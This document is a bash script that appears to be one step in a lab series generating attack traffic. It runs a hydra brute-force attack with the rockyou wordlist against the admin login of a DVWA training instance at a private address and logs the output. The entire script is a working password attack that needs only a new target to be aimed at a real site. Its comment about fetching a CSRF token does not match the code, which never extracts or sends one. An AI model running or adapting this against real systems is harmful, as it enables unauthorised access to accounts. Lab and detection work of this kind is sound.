#!/bin/bash
# 6. Password Attack - Brute force DVWA login with hydra
set -e

TARGET="172.30.0.20"
LOG_FILE="/tmp/attack_logs/password.log"

echo "[$(date '+%Y-%m-%d %H:%M:%S')] START password attack" | tee -a "$LOG_FILE"

# Get CSRF token for hydra session
COOKIE_JAR="/tmp/dvwa_cookies_pw.txt"
curl -s -c "$COOKIE_JAR" -L "http://$TARGET/login.php" > /dev/null

# Use hydra to brute-force DVWA login
# DVWA login: POST to /login.php with username, password, Login, user_token
hydra -l admin -P /usr/share/wordlists/rockyou.txt.gz \
  $TARGET http-post-form \
  "/login.php:username=^USER^&password=^PASS^&Login=Login:Location: index.php" \
  -t 4 -w 5 -f -V 2>&1 | tee -a "$LOG_FILE"

echo "[$(date '+%Y-%m-%d %H:%M:%S')] END password attack" | tee -a "$LOG_FILE"
